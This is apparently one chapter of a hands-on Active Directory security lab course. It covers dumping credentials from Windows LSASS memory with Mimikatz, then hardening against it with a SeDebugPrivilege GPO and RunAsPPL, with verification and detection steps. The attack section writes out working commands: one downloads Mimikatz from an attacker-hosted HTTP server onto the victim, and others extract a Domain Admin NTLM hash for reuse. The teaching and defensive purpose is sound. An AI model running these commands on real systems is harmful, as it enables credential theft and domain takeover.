# 02 · Credential dumping from LSASS

[⬅ 01 · NTLM relay](01-ntlm-relay-smb.md) · [README](../README.md) · Next: [03 · WMI ➡](03-wmi-lateral-movement.md)

**MITRE ATT&CK:** [T1003.001 · OS Credential Dumping: LSASS Memory](https://attack.mitre.org/techniques/T1003/001/)

## 🎯 The idea

When someone logs on to Windows, the **LSASS** process keeps their credentials in memory (NTLM hash, Kerberos tickets) so they don't have to retype their password. A **Domain Admin logged on to an ordinary server leaves their master key in that server's memory.** Anyone who becomes local administrator of that server can read it with Mimikatz.

```mermaid
flowchart LR
    A["Domain Admin logs on<br/>to WIN-APP"] --> B["LSASS stores<br/>the NTLM hash in RAM"]
    B --> C["Attacker = local admin<br/>on WIN-APP"]
    C --> D["Mimikatz reads LSASS<br/>(SeDebugPrivilege)"]
    D --> E["Domain Admin hash<br/>→ reused in chapter 05"]
```

## 📚 Key concepts

| Term | Meaning |
|---|---|
| **LSASS** (*Local Security Authority Subsystem Service*) | Windows process (`lsass.exe`) that handles authentication and caches credentials |
| **NTLM hash** | Fingerprint derived from the password. With NTLM, **the hash is as good as the password** (see chapter 05) |
| **SeDebugPrivilege** | Windows right to open and read the memory of other processes; granted to Administrators by default |
| **PPL** (*Protected Process Light*) | Mode in which only Microsoft-signed code can open a process |
| **WDigest** | Old authentication package that used to keep passwords in clear text; disabled by default since Windows 8.1 / 2012 R2 |

## ① Attack

### 1. Get Mimikatz onto WIN-APP (no Internet needed)

Kali ships Windows tools in `/usr/share/windows-resources/`:
```bash
ls /usr/share/windows-resources/mimikatz/x64/
```
![mimikatz.exe available on Kali](../images/02-lsass/01-kali-mimikatz.png)

Serve the folder over HTTP from Kali:
```bash
cd /usr/share/windows-resources/mimikatz/x64/
python3 -m http.server 8000
```
- `python3 -m http.server` runs Python's built-in web server, sharing the current folder.
- `8000` is the TCP port.

On WIN-APP (PowerShell as administrator):
```powershell
New-Item -ItemType Directory -Path C:\Tools -Force
Invoke-WebRequest -Uri http://192.168.11.64:8000/mimikatz.exe -OutFile C:\Tools\mimikatz.exe -UseBasicParsing
```
- `New-Item -ItemType Directory` creates a folder; `-Force` doesn't fail if it already exists.
- `Invoke-WebRequest` is PowerShell's "download from a URL".
- `-UseBasicParsing` avoids the Internet Explorer engine, which often fails on servers.

![Kali log: GET /mimikatz.exe 200 (delivered) to 192.168.11.19](../images/02-lsass/02-http-transfer.png)

> 🧭 This "serve from Kali, download from the victim" technique is the standard way to **transfer tools** onto a compromised host.

### 2. Dump LSASS

```powershell
cd C:\Tools
.\mimikatz.exe
```
Inside Mimikatz:
```
privilege::debug
sekurlsa::logonpasswords
```
- `privilege::debug` requests SeDebugPrivilege. Expected: `Privilege '20' OK`.
- `sekurlsa::logonpasswords` reads LSASS and lists the credentials of every logon session.

**✅ PROOF:** the NTLM hash of `ESDOWN\Administrateur` (a Domain Admin), logged on interactively.

![msv: NTLM hash of Administrateur; wdigest: Password (null)](../images/02-lsass/03-PROOF-logonpasswords.png)

**How to read it:**
- `msv → NTLM` is **the** hash: enough for Pass-the-Hash.
- `wdigest → Password : (null)` means no clear-text password, as expected on 2016. The hash is enough anyway.
- `WIN-APP$`: accounts ending in `$` are **computer accounts**. Every domain-joined machine has one, with its own hash.

## ② Hardening

Two layers: **remove the key** (debug privilege) and **change the lock** (PPL).

### Layer 1: GPO `Hardening-LSASS`: nobody gets SeDebugPrivilege

*Computer Configuration → Policies → Windows Settings → Security Settings → Local Policies → User Rights Assignment*

| English | French | Value |
|---|---|---|
| Debug programs | Déboguer les programmes | ☑ Define, **empty list** |

![Debug programs: defined, empty](../images/02-lsass/04-gpo-debug-programs.png)

### Layer 2: run LSASS as a protected process (RunAsPPL)

The **Registry** is Windows' configuration database, read at boot. We write one switch into it:
```powershell
New-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name "RunAsPPL" -Value 1 -PropertyType DWORD -Force
gpupdate /force
Restart-Computer
```
- `HKLM:\…\Control\Lsa` is the Registry key that controls LSA. `HKLM` = *HKEY_LOCAL_MACHINE*, the machine-wide configuration.
- `-Name "RunAsPPL" -Value 1` turns on "run as protected process".
- `-PropertyType DWORD` sets the data type to a 32-bit integer.
- **A reboot is required:** LSASS only starts once, at boot.

![RunAsPPL = 1 written, GPO refreshed](../images/02-lsass/05-runasppl.png)

**Analogy:** layer 1 takes the master key away from everyone; layer 2 changes the lock so that, even with a key, only Microsoft-signed tools can open the safe.

## ③ Verification

After the reboot, run Mimikatz again:

**✅ PROOF:**
- `privilege::debug` → `ERROR … c0000061`, i.e. *STATUS_PRIVILEGE_NOT_HELD* (layer 1)
- `sekurlsa::logonpasswords` → `Handle on memory (0x00000005)`; 5 = *access denied*

![Both commands fail](../images/02-lsass/06-PROOF-mimikatz-blocked.png)

To prove layer 2 **independently** of layer 1, check that Windows started LSASS as a protected process:
```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=12} | Where-Object ProviderName -like '*Wininit*' | Select-Object -First 1 | Format-List TimeCreated, Message
```
Expected: *"LSASS.exe was started as a protected process with level: 4"*.

## 🔍 Detection

- Sysmon event **10** (*ProcessAccess*) with `TargetImage = lsass.exe` from an unusual process
- EDR alerts on known Mimikatz behaviour; event **4703** (token right adjusted) for SeDebugPrivilege

## 💡 Lessons (what to write in an audit report)

- **PPL is not bulletproof:** an admin can load a signed driver (Mimikatz ships `mimidrv.sys`) to remove the protection. It raises the bar but doesn't end the game.
- **Hashes already stolen stay valid.** Hardening LSASS today does not protect a hash dumped yesterday; only a password change does.
- The real fix is organisational: **tiering** (Domain Admins never log on to ordinary servers), the **Protected Users** group, **Credential Guard** (credentials isolated by virtualisation-based security), and **LAPS** for local admin passwords.

[⬅ 01 · NTLM relay](01-ntlm-relay-smb.md) · [README](../README.md) · Next: [03 · WMI ➡](03-wmi-lateral-movement.md)
